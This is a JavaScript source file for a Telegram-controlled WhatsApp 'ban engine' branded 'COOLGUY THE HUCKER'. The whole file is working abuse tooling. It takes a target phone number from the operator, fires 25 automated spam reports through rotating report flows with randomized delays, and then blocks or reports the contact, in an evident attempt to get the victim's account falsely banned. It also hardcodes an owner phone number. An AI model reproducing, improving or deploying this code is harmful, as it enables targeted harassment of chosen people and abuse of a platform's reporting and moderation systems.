/**
 * 🔴 𝗖𝗢𝗢𝗟𝗚𝗨𝗬 𝗕𝗔𝗡𝗡𝗜𝗡𝗚 𝗠𝗗 v2.0 — TELEGRAM CONTROL EDITION
 * ✦ Powered by COOLGUY THE HUCKER ✦
 * Pairing code → Telegram (never Render logs)
 * Commands → Telegram
 */

import makeWASocket, {
  useMultiFileAuthState,
  makeCacheableSignalKeyStore,
  fetchLatestWaWebVersion,
  fetchLatestBaileysVersion,
  DisconnectReason,
  Browsers,
} from '@zervonexx/baileys'
import pino from 'pino'

// ════════════════ CONFIG ════════════════
const OWNER_NUM = '256750765838'
const SESSION_DIR = 'coolguy_session'
const PIC_URL = 'https://files.catbox.moe/teeata.jpg'
const BRAND = 'Powered by COOLGUY THE HUCKER'
const BOT_NAME = '𝗖𝗢𝗢𝗟𝗚𝗨𝗬 𝗕𝗔𝗡𝗡𝗜𝗡𝗚 𝗠𝗗'

// Telegram — from Render environment, NEVER hardcode
const TG_TOKEN = process.env.TELEGRAM_TOKEN || ''
const TG_CHAT = process.env.TELEGRAM_CHAT || ''
const TG_API = `https://api.telegram.org/bot${TG_TOKEN}`
const TG_POLL_MS = 1500

const REPORT_ROUNDS = 25
const REPORT_DELAY_MIN = 200
const REPORT_DELAY_MAX = 600
const logger = pino({ level: 'silent' })

const SPAM_FLOWS = [
  'overflow_menu_report',
  'message_menu',
  'chat',
  'account_info_report',
  'chat_fmx_card_safety_tools_report',
  'user_initiated_chat_suspicious_banner_safety_tools_report',
]

// ════════════════ STATE ════════════════
const state = { sock: null, awaiting: null } // awaiting: null | 'ban'

// ════════════════ TELEGRAM (pure fetch — no deps) ════════════════
async function tg(method, body = {}) {
  try {
    const res = await fetch(`${TG_API}/${method}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body),
    })
    return await res.json()
  } catch (e) {
    console.log('[TG] send fail:', e.message)
    return null
  }
}

async function tgSend(text) {
  if (!TG_TOKEN || !TG_CHAT) return
  await tg('sendMessage', {
    chat_id: TG_CHAT,
    text,
    parse_mode: 'HTML',
    disable_web_page_preview: true,
  })
}

async function tgSendPhoto(caption) {
  if (!TG_TOKEN || !TG_CHAT) return
  await tg('sendPhoto', {
    chat_id: TG_CHAT,
    photo: PIC_URL,
    caption,
    parse_mode: 'HTML',
  })
}

// ---- Telegram inline keyboard (the "hot red buttons") ----
function tgMenuKeyboard() {
  return {
    inline_keyboard: [
      [{ text: '🚫 BAN A NUMBER', callback_data: 'ban_number' }],
      [{ text: '📊 ENGINE STATUS', callback_data: 'status' }],
      [{ text: 'ℹ️ ABOUT', callback_data: 'about' }],
    ],
  }
}

// ---- Telegram command listener (long-poll) ----
async function pollTelegram() {
  let offset = 0
  while (true) {
    try {
      const res = await fetch(`${TG_API}/getUpdates?timeout=25&offset=${offset}`)
      const data = await res.json()
      if (!data.ok) { await new Promise(r => setTimeout(r, 3000)); continue }

      for (const upd of data.result) {
        offset = upd.update_id + 1

        // button presses
        if (upd.callback_query) {
          const cb = upd.callback_query
          if (String(cb.from.id) !== TG_CHAT) continue // owner lock
          await tg('answerCallbackQuery', { callback_query_id: cb.id })
          await handleTelegramCommand(cb.data, cb.message.chat.id)
          continue
        }
        // messages
        if (upd.message) {
          const m = upd.message
          if (String(m.from?.id) !== TG_CHAT) continue // owner lock
          const text = (m.text || '').trim()
          await handleTelegramCommand(text, m.chat.id)
        }
      }
    } catch (e) {
      await new Promise(r => setTimeout(r, 3000))
    }
  }
}

async function handleTelegramCommand(cmd, chatId) {
  // awaiting target number?
  if (state.awaiting === 'ban' && !cmd.startsWith('/')) {
    const digits = cmd.replace(/\D/g, '')
    if (digits.length < 7) {
      await tg('sendMessage', { chat_id: chatId, text: '❌ Invalid number. Send digits only, e.g. <code>256712345678</code>', parse_mode: 'HTML' })
      return
    }
    state.awaiting = null
    await tg('sendMessage', { chat_id: chatId, text: `🎯 Target locked: <code>${digits}</code>\n💀 Launching strikes...`, parse_mode: 'HTML' })
    await banTarget(digits)
    return
  }

  if (cmd === '/cancel') {
    state.awaiting = null
    await tg('sendMessage', { chat_id: chatId, text: '❌ Aborted.' })
    return
  }
  if (cmd === '/start' || cmd === '/menu') {
    await tg('sendPhoto', {
      chat_id: chatId,
      photo: PIC_URL,
      caption:
`🔴 <b>${BOT_NAME}</b> 🔴
⚔️ BAN ENGINE ONLINE ⚔️

👑 Owner: <code>+${OWNER_NUM}</code>
🛡️ Status: ${state.sock ? '🟢 CONNECTED' : '🔴 DISCONNECTED'}
📨 Strikes per ban: ${REPORT_ROUNDS}
🔄 Flow rotation: ${SPAM_FLOWS.length} entry points

<i>${BRAND}</i>`,
      parse_mode: 'HTML',
      reply_markup: tgMenuKeyboard(),
    })
    return
  }
  if (cmd === 'ban_number' || cmd === '/ban') {
    state.awaiting = 'ban'
    await tg('sendMessage', { chat_id: chatId, text: '🚫 Send the target number now (digits only).\nCountry code + number, e.g. <code>256712345678</code>\n\n/cancel to abort.', parse_mode: 'HTML' })
    return
  }
  if (cmd === 'status' || cmd === '/status') {
    await tg('sendMessage', {
      chat_id: chatId,
      text:
`📊 <b>ENGINE STATUS</b>

⚡ Engine: ${state.sock ? '🟢 ARMED' : '🔴 OFFLINE'}
📨 Strikes per ban: ${REPORT_ROUNDS}
🔄 Flows: ${SPAM_FLOWS.length}
🔒 Auto-block: ✅ ENABLED
👑 Owner: <code>+${OWNER_NUM}</code>

<i>${BRAND}</i>`,
      parse_mode: 'HTML',
    })
    return
  }
  if (cmd === 'about' || cmd === '/about') {
    await tg('sendPhoto', {
      chat_id: chatId,
      photo: PIC_URL,
      caption:
`ℹ️ <b>${BOT_NAME} v2.0</b>

Telegram-controlled WhatsApp ban engine.
Press a button → send a number → strikes land 💥

👑 <b>COOLGUY THE HUCKER</b>

<i>${BRAND}</i>`,
      parse_mode: 'HTML',
    })
    return
  }
}

// ════════════════ HELPERS ════════════════
const sleep = (ms) => new Promise((r) => setTimeout(r, ms))
const rand = (min, max) => Math.floor(min + Math.random() * (max - min))

async function doReport(sock, jid, flow) {
  try {
    const r = await sock.reportSpam(jid, { spamFlow: flow, maxMessages: 5 })
    return r?.reported === true || r?.reported === undefined
  } catch {
    try {
      const r = await sock.reportSpam(jid, { flow })
      return r?.reported === true
    } catch {
      return false
    }
  }
}

// ════════════════ BAN ENGINE ════════════════
async function banTarget(targetDigits) {
  const sock = state.sock
  if (!sock) {
    await tgSend(`❌ WhatsApp not connected — cannot strike <code>${targetDigits}</code>`)
    return
  }
  const targetJid = `${targetDigits}@s.whatsapp.net`
  let ok = 0, fail = 0
  const started = Date.now()

  await tgSendPhoto(
`🔴 <b>${BOT_NAME}</b> 🔴

💀 <b>TARGET LOCKED:</b> <code>${targetDigits}</code>
🔥 <b>STRIKES:</b> ${REPORT_ROUNDS} incoming...
⏳ Engine running...

<i>${BRAND}</i>`)

  for (let i = 0; i < REPORT_ROUNDS; i++) {
    const flow = SPAM_FLOWS[i % SPAM_FLOWS.length]
    try {
      const good = await doReport(sock, targetJid, flow)
      good ? ok++ : fail++
      console.log(`  [${String(i + 1).padStart(2, '0')}/${REPORT_ROUNDS}] ${flow} → ${good ? 'OK' : 'REJ'}`)
    } catch (e) {
      fail++
      console.log(`  [${String(i + 1).padStart(2, '0')}/${REPORT_ROUNDS}] error: ${e.message}`)
    }
    await sleep(rand(REPORT_DELAY_MIN, REPORT_DELAY_MAX))
  }

  let blocked = false
  try {
    await sock.updateBlockStatus(targetJid, 'block')
    blocked = true
  } catch {
    try {
      await sock.reportContact(targetJid)
      blocked = true
    } catch {}
  }

  const secs = ((Date.now() - started) / 1000).toFixed(1)
  await tgSend(
`🔴 <b>${BOT_NAME}</b> 🔴

💥💥 <b>BAN STRIKE COMPLETE</b> 💥💥

🎯 Target: <code>${targetDigits}</code>
📨 Reports landed: <b>${ok}</b>
🚫 Rejected: ${fail}
🔒 Block: ${blocked ? '✅ APPLIED' : '❌ FAILED'}
⏱️ Duration: ${secs}s

<i>${BRAND}</i>`)
}

// ════════════════ MAIN ════════════════
async function startCoolguy() {
  if (!TG_TOKEN || !TG_CHAT) {
    console.log('[COOLGUY] WARNING: TELEGRAM_TOKEN / TELEGRAM_CHAT not set — pairing code will only show here in logs')
  }

  const { state: authState, saveCreds } = await useMultiFileAuthState(SESSION_DIR)
  const alreadyPaired = !!authState.creds.registered

  let version
  try {
    version = (await fetchLatestWaWebVersion({})).version
  } catch {
    try { version = (await fetchLatestBaileysVersion()).version } catch {}
  }

  const sock = makeWASocket({
    version,
    auth: {
      creds: authState.creds,
      keys: makeCacheableSignalKeyStore(authState.keys, logger),
    },
    browser: Browsers.ubuntu('Chrome'),
    logger,
    markOnlineOnConnect: false,
    syncFullHistory: false,
    autoFollowNewsletter: false,
  })
  state.sock = sock

  // ══ PAIRING: code goes to TELEGRAM, never printed in logs ══
  if (!alreadyPaired && TG_TOKEN && TG_CHAT) {
    sock.ev.once('connection.update', async (u) => {
      if (u.connection !== 'connecting') return
      try {
        const code = await sock.requestPairingCode(OWNER_NUM.replace(/\D/g, ''), 'COOLGUY')
        console.log('[COOLGUY] pairing code delivered to Telegram') // never the code itself
        await tgSend(
`🔑 <b>PAIRING CODE</b>

<code><b>${code}</b></code>

Open WhatsApp on <code>+${OWNER_NUM}</code>:
▸ Linked Devices
▸ Link with phone number
▸ Enter this code

⏳ Code expires in minutes — do it now.
<i>${BRAND}</i>`)
      } catch (e) {
        await tgSend(`❌ Pairing code request failed: <code>${e.message}</code>`)
      }
    })
  } else if (!alreadyPaired) {
    // no Telegram configured — fallback to logs so it still works
    try {
      const code = await sock.requestPairingCode(OWNER_NUM.replace(/\D/g, ''), 'COOLGUY')
      console.log(`[COOLGUY] PAIRING CODE → ${code}`)
    } catch {}
  }

  sock.ev.on('creds.update', saveCreds)

  sock.ev.on('connection.update', ({ connection, lastDisconnect }) => {
    if (connection === 'open') {
      console.log('[COOLGUY] ✅ WhatsApp connected')
      tgSend(`✅ <b>WhatsApp CONNECTED</b>\nEngine armed. Send <code>/menu</code>\n\n<i>${BRAND}</i>`)
    }
    if (connection === 'close') {
      const code = lastDisconnect?.error?.output?.statusCode
      if (code !== DisconnectReason.loggedOut) {
        console.log(`[COOLGUY] reconnecting (code ${code})...`)
        setTimeout(startCoolguy, 3000)
      } else {
        console.log('[COOLGUY] logged out — wipe coolguy_session, redeploy, re-pair via Telegram')
        tgSend(`🔴 <b>WhatsApp LOGGED OUT</b>\nSession invalid. Redeploy to re-pair.`)
      }
    }
  })
}

// ════════════════ BOOT ════════════════
startCoolguy().catch((e) => console.error('[COOLGUY] fatal:', e.message))
if (TG_TOKEN && TG_CHAT) pollTelegram()
